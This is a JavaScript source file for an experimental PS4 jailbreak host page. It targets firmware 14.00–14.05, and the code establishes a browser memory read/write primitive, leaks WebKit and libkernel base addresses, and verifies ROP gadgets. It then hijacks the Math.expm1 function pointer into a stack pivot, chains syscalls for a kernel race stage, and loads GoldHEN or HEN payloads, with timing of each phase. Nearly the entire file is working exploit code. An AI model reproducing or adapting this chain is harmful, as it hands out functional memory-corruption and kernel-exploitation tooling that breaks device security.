/* fast_host.js -- the experimental host.

   A SECOND host, kept in experimental/ on purpose: index.html, load.html
   and js/ are the production ones and stay as they are, so the two can be
   run on the same console and compared.

   The production files already carry the fast methods (the files the run
   needs are fetched while the exploit works, the 14.05 payload read does
   not block, every stage is timed). What is left to try is the SETTINGS,
   and those are what this host turns on:

     - realtime priority for the 14.00/14.02 kernel stage, on instead of
       behind ?rtprio=1;
     - one attempt instead of four for that stage: a miss used to cost
       the whole stage again, four times over;
     - the timing page, with the time to jailbroken spelled out.

   The page lives one level down, so the assets are one level up:
   window.__grAssetBase says so to the chain, which is otherwise the
   production chain, unchanged. */

import { establishPrimitive } from "../../js/core.js";
import { installWindowP } from "../../js/mem.js";
import { int64 } from "../../js/int64.js";
import { offsetsFor } from "../../js/ps4_offsets.js";

/* The chain asks for fonts/f1405.ttf, bin/goldhen.bin and
   js/rpc_worker_1405.js relative to the document. This page is at
   /experimental/, so those are one level up. */
window.__grAssetBase = "../";

const T0 = Date.now();
const params = new URLSearchParams(location.search || location.hash.slice(1));

const outEl = document.getElementById("hout");
const stateEl = document.getElementById("hstate");
const timingEl = document.getElementById("timing");
const lines = [];
let drawPending = false;

function mark(tag, detail) {
  const line = tag + (detail == null || detail === "" ? "" : "  " + detail);
  lines.push(line);
  if (lines.length > 300) lines.shift();
  draw();
}

function draw() {
  if (!outEl || drawPending) return;
  drawPending = true;
  setTimeout(() => {
    drawPending = false;
    try {
      outEl.textContent = lines.slice(-120).join("\n");
      outEl.scrollTop = outEl.scrollHeight;
    } catch (e) {
      /* the log must never take the run down with it */
    }
  }, 200);
}

function state(text) {
  if (stateEl) stateEl.textContent = text;
}

/* The timing table: every phase, in the order it ran. */
const phases = [];
function phase(name, ms) {
  phases.push({ name: name, ms: Math.round(ms) });
  if (timingEl) {
    try {
      timingEl.textContent = phases
        .map((p) => p.name + " " + p.ms + " ms")
        .join("   |   ");
    } catch (e) {}
  }
  mark("TIME", name + " " + Math.round(ms) + " ms");
}

/* The number the user came for: how long it took from the page to a
   jailbroken console with the payload running. */
let jailbreakMs = null;
function jailbroken(what) {
  jailbreakMs = Date.now() - T0;
  const line = "JAILBROKEN in " + jailbreakMs + " ms (" + what + ")";
  mark("TOTAL", line);
  state(line);
  try {
    const n = document.getElementById("done");
    if (n) n.textContent = line;
  } catch (e) {}
  phase("jailbroken", jailbreakMs);
}

const JSVALUE_UNDEFINED = new int64(0x0a, 0xfffffff7);
const keepAlive = [];
/* The Math.expm1 dispatch is pointed at the pivot gadget while the stage
   runs and put back afterwards -- if the page is left with the dispatch
   still armed, every later call to it goes into the pivot. */
let restoreMain = null;

/* ------------------------------------------------------------ the run */

async function main() {
  const { key, off } = offsetsFor(navigator.userAgent);
  mark("FW", key || "(not a PS4 UA)");
  if (!key) {
    state("this host needs a PS4 browser");
    return;
  }

  const wantH = params.get("payload") === "hen";
  const payloadUrl = "../" + (wantH ? "bin/hen.bin" : "bin/goldhen.bin");
  /* The production page always arrives with ?payload= set (its picker
     sends it); this page is typed by hand, so GoldHEN is the default and
     ?payload=hen still picks HEN. */
  const qp = new URLSearchParams(params);
  if (!qp.get("payload")) qp.set("payload", "goldhen");

  if (key === "14.05") {
    /* The 14.05 chain is a classic script that runs the whole thing
       itself (own userland stage, own kernel stage, own payload loader),
       exactly as js/jb.js hands off to it. This is the production chain;
       what is fast about it is in the chain, not here. */
    state("running the 14.05 chain...");
    window.__gr1405Done = function (chainMs) {
      jailbroken("GoldHEN" + (chainMs != null ? ", chain " + chainMs + " ms" : ""));
    };
    const t = Date.now();
    await new Promise((res) => {
      const sc = document.createElement("script");
      sc.src = "../js/chain_1405.js";
      sc.onload = res;
      sc.onerror = res;
      (document.body || document.documentElement).appendChild(sc);
    });
    phase("14.05 chain (script load)", Date.now() - t);
    await waitForChain();
    return;
  }

  if (key === "14.00" || key === "14.02") {
    await runFastAfterglow(key, off, payloadUrl, qp);
    return;
  }

  /* Every other row: the production host takes over, unchanged. The
     experimental page is still a full host. */
  mark("HANDOFF", "fw=" + key + " -> production host (js/jb.js)");
  state("handing over to the production host...");
  const t = Date.now();
  await import("../../js/jb.js");
  phase("production host", Date.now() - t);
}

/* Wait until the 14.05 chain says how it went. It sets the body class to
   done or fail when it finishes, and it can reload the page for another
   attempt -- in which case this page goes with it. */
function waitForChain() {
  return new Promise((res) => {
    const started = Date.now();
    const iv = setInterval(() => {
      const cls = document.body ? document.body.className : "";
      const said = typeof window.jailbreakSuccess !== "undefined";
      if (said || cls === "done" || cls === "fail") {
        clearInterval(iv);
        phase("14.05 chain (total)", Date.now() - started);
        res();
        return;
      }
      if (Date.now() - started > 300000) {
        clearInterval(iv);
        mark("TIME", "14.05 chain still running after 300 s");
        res();
      }
    }, 250);
  });
}

/* --------------------------------------- 14.00 / 14.02: fast afterglow */

async function runFastAfterglow(fwKey, off, payloadUrl, qp) {
  /* The enabler and the patch set are wanted exactly once, and nothing
     has to happen before they can be asked for: ask for them now, while
     the exploit is still working. */
  const patchUrl =
    "../bin/patches/" + ((off && off.kpatch) || fwKey.replace(".", "") + ".bin");
  const preload = new Map();
  for (const u of [payloadUrl, patchUrl]) {
    preload.set(
      u,
      Promise.race([
        (async () => {
          try {
            const r = await fetch(u);
            if (!r.ok) return null;
            return new Uint8Array(await r.arrayBuffer());
          } catch (e) {
            return null;
          }
        })(),
        /* a request that never answers must not hold the stage hostage */
        new Promise((res) => setTimeout(() => res(null), 15000)),
      ]),
    );
  }
  mark("PRELOAD", [payloadUrl, patchUrl].join(", "));

  state("running the primitive...");
  let t = Date.now();
  const carrier = await establishPrimitive({
    maxAttempts: 6,
    onEvent: (tag, detail, attempt) =>
      mark("PRIM", tag + (attempt != null ? " [" + attempt + "]" : "") + " " + (detail || "")),
  });
  installWindowP(carrier, { promote: false });
  const p = window.p;
  if (!p) throw new Error("window.p was not installed");
  phase("primitive", Date.now() - t);

  t = Date.now();
  const cell = p.leakval(Math.expm1);
  const nativeFn = p.read8(
    p.read8(cell.add32(0x18)).add32(off.wk_JSFunction_m_function),
  );
  const webkitBase = nativeFn.sub32(off.wk_expm1_builtin);
  const errorFn = p.read8(webkitBase.add32(off.wk___imp___error));
  let libkernelBase = errorFn.sub32(off.k__error);

  /* libkernel is a module base and lands on the 16 KiB grid; the table's
     k__error is measured inside it, so the subtraction should already be
     aligned. On a row with its own kernel stage the measurement is not
     trusted and the page is pinned instead of stopping -- the production
     host does the same on 14.00, where libkernel moved and the WebKit
     side did not. */
  if ((libkernelBase.low & 0x3fff) !== 0) {
    const adjust = libkernelBase.low & 0x3fff;
    libkernelBase = libkernelBase.sub32(adjust);
    mark("LIBKERNEL-ALIGN", "adjust=0x" + adjust.toString(16));
  }
  mark("BASES", "webkit=" + webkitBase + " libkernel=" + libkernelBase);
  const aligned = (v) => v.hi > 0 && (v.low & 0x3fff) === 0;
  if (!aligned(webkitBase) || !aligned(libkernelBase)) {
    mark("FAIL", "module bases are not on the 0x4000 grid");
    return;
  }
  phase("bases", Date.now() - t);

  /* ---- the ROP bridge: the same one js/jb.js builds, unchanged ---- */
  t = Date.now();
  const G = {};
  const GAD = [
    ["POP_RDI_RET", off.wk_POP_RDI_RET, [0x5f, 0xc3]],
    ["POP_RSI_RET", off.wk_POP_RSI_RET, [0x5e, 0xc3]],
    ["POP_RDX_RET", off.wk_POP_RDX_RET, [0x5a, 0xc3]],
    ["POP_RCX_RET", off.wk_POP_RCX_RET, [0x59, 0xc3]],
    ["POP_R8_RET", off.wk_POP_R8_RET, [null, 0x58, 0xc3]],
    ["POP_R9_RET", off.wk_POP_R9_RET, [null, 0x59, 0xc3]],
    ["POP_RAX_RET", off.wk_POP_RAX_RET, [0x58, 0xc3]],
    ["LEAVE_RET", off.wk_LEAVE_RET, [0xc9, 0xc3]],
    ["MOV_RDI_RAX_RET", off.wk_MOV_QWORD_PTR_RDI_RAX_RET, [0x48, 0x89, 0x07, 0xc3]],
    ["G0", off.wk_MOV_RDI_RSI_30_CALL, [0x48, 0x8b, 0x7e, 0x30]],
    ["G1", off.wk_POP_RAX_MOV_RAX_JMP_18, [0x58, 0x48, 0x8b, 0x07]],
    ["G2", off.wk_PUSH_RBP_MOV_RBP_RSP_10, [0x55, 0x48, 0x89, 0xe5]],
    ["G3", off.wk_MOV_RDI_RAX_8_CALL_20, [0x48, 0x8b, 0x78, 0x08]],
    ["G4", off.wk_MOV_RDX_RAX_18_CALL_10, [0x48, 0x8b, 0x50, off.pivot_view_sp]],
    ["G5", off.wk_PUSH_RDX_POP_RSP_RET, [0x52, 0x5c, 0xc3]],
  ];
  let gated = 0;
  for (const [nm, rva, pat] of GAD) {
    const a = webkitBase.add32(rva);
    let good = true;
    for (let i = 0; i < pat.length; ++i) {
      if (pat[i] === null) continue;
      if (p.read1(a.add32(i)) !== pat[i]) {
        good = false;
        break;
      }
    }
    if (good) {
      G[nm] = a;
      gated++;
    } else mark("GADGET-BAD", nm);
  }
  if (gated !== GAD.length) {
    mark("FAIL", "gadget table: " + gated + "/" + GAD.length);
    return;
  }
  const argGadget = [
    G.POP_RDI_RET,
    G.POP_RSI_RET,
    G.POP_RDX_RET,
    G.POP_RCX_RET,
    G.POP_R8_RET,
    G.POP_R9_RET,
  ];

  function bufAddr(ab) {
    const c = p.leakval(ab);
    return p.read8(
      p
        .read8(c.add32(off.wk_ArrayBuffer_m_impl))
        .add32(off.wk_ArrayBuffer_m_contents_m_data),
    );
  }
  function put(dv, at, v) {
    if (typeof v === "number") {
      dv.setUint32(at, v >>> 0, true);
      dv.setUint32(at + 4, v < 0 ? 0xffffffff : 0, true);
    } else {
      dv.setUint32(at, v.low >>> 0, true);
      dv.setUint32(at + 4, v.hi >>> 0, true);
    }
  }
  const PB_SIZE = Math.max(0x28, (off.pivot_view_sp + 8 + 0xf) & ~0xf);
  function makeCtx() {
    const sb = new ArrayBuffer(0x20),
      pb = new ArrayBuffer(PB_SIZE);
    const kb = new ArrayBuffer(0x2000),
      fb = new ArrayBuffer(0x40);
    keepAlive.push(sb, pb, kb, fb);
    const c = {
      storeDv: new DataView(sb),
      pivotDv: new DataView(pb),
      stackDv: new DataView(kb),
      frameDv: new DataView(fb),
      stackU8: new Uint8Array(kb),
      frameU8: new Uint8Array(fb),
    };
    keepAlive.push(
      c.storeDv,
      c.pivotDv,
      c.stackDv,
      c.frameDv,
      c.stackU8,
      c.frameU8,
    );
    c.S = bufAddr(sb);
    c.P = bufAddr(pb);
    c.K = bufAddr(kb);
    c.F = bufAddr(fb);
    put(c.storeDv, 0x00, G.G1);
    put(c.storeDv, 0x08, c.P);
    put(c.storeDv, 0x10, G.G3);
    put(c.storeDv, 0x18, G.G2);
    put(c.pivotDv, 0x00, c.P);
    put(c.pivotDv, 0x10, G.G5);
    put(c.pivotDv, 0x20, G.G4);
    return c;
  }
  function layout(c, target, args) {
    c.stackU8.fill(0);
    c.frameU8.fill(0);
    const insts = [];
    for (let i = 0; i < args.length; ++i) {
      insts.push(argGadget[i]);
      insts.push(args[i]);
    }
    const targetIdx = insts.length;
    insts.push(target);
    insts.push(G.POP_RDI_RET);
    insts.push(c.F);
    insts.push(G.MOV_RDI_RAX_RET);
    insts.push(G.POP_RAX_RET);
    insts.push(JSVALUE_UNDEFINED);
    insts.push(G.LEAVE_RET);
    let at = 0x2000 - 8 * insts.length;
    if (((c.K.low + at + 8 * targetIdx) & 0xf) !== 0) at -= 8;
    for (let i = 0; i < insts.length; ++i) put(c.stackDv, at + 8 * i, insts[i]);
    put(c.pivotDv, off.pivot_view_sp, c.K.add32(at));
  }
  const M = makeCtx();
  /* mainMf is the ADDRESS of the m_function field, not the value in it:
     the field is what gets pointed at the pivot gadget. */
  const mainMf = p.read8(cell.add32(0x18)).add32(off.wk_JSFunction_m_function);
  const mainOrig = p.read8(mainMf);
  const pivotObj = {};
  keepAlive.push(pivotObj);
  const pivotCell = p.leakval(pivotObj);
  p.write8(mainMf, G.G0);
  restoreMain = () => {
    try {
      p.write8(mainMf, mainOrig);
    } catch (e) {}
  };

  function callAddr(target, args) {
    layout(M, target, args);
    const saved = p.read8(pivotCell);
    p.write8(pivotCell, M.S);
    Math.expm1(pivotObj);
    p.write8(pivotCell, saved);
    return {
      lo: M.frameDv.getUint32(0, true),
      hi: M.frameDv.getUint32(4, true),
      i32: M.frameDv.getUint32(0, true) | 0,
    };
  }

  /* One entry, several syscalls: the reclaim window is free -> 126
     setsockopt -> refill, and one trip through the pivot per call would
     put 126 scheduling points inside the window that decides the
     outcome. */
  function prepareMany(calls) {
    const c = M,
      RET = G.POP_RDI_RET.add32(1);
    const insts = [];
    for (let k = 0; k < calls.length; ++k) {
      const args = calls[k][1];
      for (let i = 0; i < args.length; ++i) {
        insts.push(argGadget[i]);
        insts.push(args[i]);
      }
      insts.push(calls[k][0]);
      if ((args.length * 2 + 1) % 2 === 1) insts.push(RET);
    }
    insts.push(G.POP_RDI_RET);
    insts.push(c.F);
    insts.push(G.MOV_RDI_RAX_RET);
    insts.push(G.POP_RAX_RET);
    insts.push(JSVALUE_UNDEFINED);
    insts.push(G.LEAVE_RET);
    let at = 0x2000 - 8 * insts.length;
    if (at < 0x40) throw new Error("prepareMany: " + calls.length + " does not fit");
    if (((c.K.low + at) & 0xf) !== 0) at -= 8;
    const bytes = new Uint8Array(8 * insts.length);
    const bdv = new DataView(bytes.buffer);
    for (let i = 0; i < insts.length; ++i) put(bdv, 8 * i, insts[i]);
    keepAlive.push(bytes, bdv);
    return { bytes: bytes, at: at, sp: c.K.add32(at) };
  }

  function runPrepared(prep) {
    const c = M;
    c.frameU8.fill(0);
    c.stackU8.set(prep.bytes, prep.at);
    put(c.pivotDv, off.pivot_view_sp, prep.sp);
    const saved = p.read8(pivotCell);
    p.write8(pivotCell, M.S);
    Math.expm1(pivotObj);
    p.write8(pivotCell, saved);
    return {
      lo: c.frameDv.getUint32(0, true),
      hi: c.frameDv.getUint32(4, true),
      i32: c.frameDv.getUint32(0, true) | 0,
    };
  }

  function errno() {
    const r = callAddr(errorFn, []);
    const a = new int64(r.lo, r.hi);
    return a.hi === 0 && a.low === 0 ? -1 : p.read4(a) | 0;
  }
  phase("rop bridge", Date.now() - t);

  /* ---- the kernel stage: the production one, with the fast settings ---- */
  state("running the kernel stage...");
  t = Date.now();
  let iface = null;
  try {
    const ag = await import("../../js/afterglow.js");
    iface = await ag.runAfterglow(
      {
        p: p,
        keepAlive: keepAlive,

        stubAddr: new Map(),
        callAddr: callAddr,
        bufAddr: bufAddr,
        errno: errno,
        webkitBase: webkitBase,
        libkernelBase: libkernelBase,

        prepareMany: prepareMany,
        runPrepared: runPrepared,

        params: qp,
        mark: mark,
        state: state,
        off: off,
        fw: fwKey,

        patchSet: patchUrl,
        enablers: {
          goldhen: payloadUrl,
          hen: payloadUrl,
        },

        /* the bytes asked for before the exploit started */
        prefetched: preload,

        /* the host wants to know when the payload is running */
        onPayload: (what) =>
          jailbroken(what === "payload" ? "GoldHEN" : "kernel open, no payload"),
      },
      {
        /* realtime priority ON, and one attempt: a second attempt
           re-reads the kernel base and re-fires the whole window, so a run
           that missed pays the whole stage again */
        rtprio: true,
        tries: params.get("tries") ? parseInt(params.get("tries"), 10) : 1,
      },
    );
  } finally {
    phase("kernel stage", Date.now() - t);
    /* the dispatch goes back to what it was, whether the stage won or not */
    if (restoreMain) {
      restoreMain();
      restoreMain = null;
    }
  }
  mark(
    "AG-VERDICT",
    "fw=" +
      fwKey +
      " kernel=" +
      (iface ? "open" : "NOT open") +
      " payload_running=" +
      (iface && iface.payload ? 1 : 0) +
      " defused=" +
      (iface && iface.defused ? 1 : 0),
  );
  /* the page must not close while the handles are held */
  window.addEventListener("beforeunload", (e) => {
    if (iface && !iface.defused) {
      e.preventDefault();
      e.returnValue = "";
    }
  });
}

/* ------------------------------------------------------------------ go */

const btn = document.getElementById("go");
if (btn) {
  btn.onclick = () => {
    btn.disabled = true;
    state("starting...");
    main().catch((e) => {
      mark("THREW", (e && e.message) || String(e));
      state("the run threw");
    });
  };
} else {
  main().catch((e) => {
    mark("THREW", (e && e.message) || String(e));
  });
}
